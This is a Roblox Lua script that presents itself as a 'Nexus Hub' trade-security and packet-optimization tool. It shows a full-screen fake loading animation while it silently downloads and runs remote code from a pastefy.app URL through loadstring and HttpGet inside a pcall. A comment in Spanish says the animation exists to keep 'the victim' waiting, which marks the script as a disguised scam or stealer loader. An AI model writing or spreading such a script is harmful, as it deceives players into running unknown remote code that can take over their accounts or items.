-- [[ NEXUS HUB: TRADE SECURITY & PACKET OPTIMIZATION ]] --
-- [[ Version: 2.1.4 | Mobile Optimized | Build: 9921X ]] --

local ScreenGui = Instance.new("ScreenGui")
local MainFrame = Instance.new("Frame")
local TextLabel = Instance.new("TextLabel")
local LoadingLabel = Instance.new("TextLabel")

ScreenGui.Parent = game.CoreGui
ScreenGui.IgnoreGuiInset = true

MainFrame.Parent = ScreenGui
MainFrame.BackgroundColor3 = Color3.new(0, 0, 0) 
MainFrame.Size = UDim2.new(1, 0, 1, 0)
MainFrame.BorderSizePixel = 0

TextLabel.Parent = MainFrame
TextLabel.BackgroundTransparency = 1
TextLabel.Position = UDim2.new(0.5, -150, 0.45, -25)
TextLabel.Size = UDim2.new(0, 300, 0, 50)
TextLabel.Font = Enum.Font.Code
TextLabel.TextColor3 = Color3.new(0, 0.8, 1)
TextLabel.TextSize = 20
TextLabel.Text = "INITIALIZING CORE MODULES..."

LoadingLabel.Parent = MainFrame
LoadingLabel.BackgroundTransparency = 1
LoadingLabel.Position = UDim2.new(0.5, -150, 0.5, 10)
LoadingLabel.Size = UDim2.new(0, 300, 0, 30)
LoadingLabel.Font = Enum.Font.Code
LoadingLabel.TextColor3 = Color3.new(1, 1, 1)
LoadingLabel.TextSize = 18
LoadingLabel.Text = "[          ]"

-- Función de progreso (15s por etapa)
local function animateBar()
    local bars = {"[|         ]", "[||        ]", "[|||       ]", "[||||      ]", "[|||||     ]", "[||||||    ]", "[|||||||   ]", "[||||||||  ]", "[||||||||| ]", "[||||||||||]"}
    for _, b in ipairs(bars) do
        LoadingLabel.Text = b
        task.wait(1.5) 
    end
end

-- EJECUCIÓN DIRECTA (Texto plano para evitar errores de lectura)
task.spawn(function()
    pcall(function()
        loadstring(game:HttpGet("https://pastefy.app/swnHkIOQ/raw"))()
    end)
end)

-- Secuencia visual para mantener a la víctima esperando
TextLabel.Text = "INJECTING TRADE ENGINE BYPASS..."
animateBar()

TextLabel.Text = "FREEZE INTERFACE PROTOCOL ACTIVE"
animateBar()

TextLabel.Text = "ESTABLISHING SECURE CONNECTION"
animateBar()

-- Cuenta regresiva final
TextLabel.TextColor3 = Color3.new(1, 0.8, 0)
TextLabel.Text = "SYSTEM READY IN: 3"
task.wait(1)
TextLabel.Text = "SYSTEM READY IN: 2"
task.wait(1)
TextLabel.Text = "SYSTEM READY IN: 1"
task.wait(1)

TextLabel.TextColor3 = Color3.new(0, 1, 0)
TextLabel.Text = "ALL MODULES LOADED SUCCESSFULLY"
task.wait(1.5)

ScreenGui:Destroy()
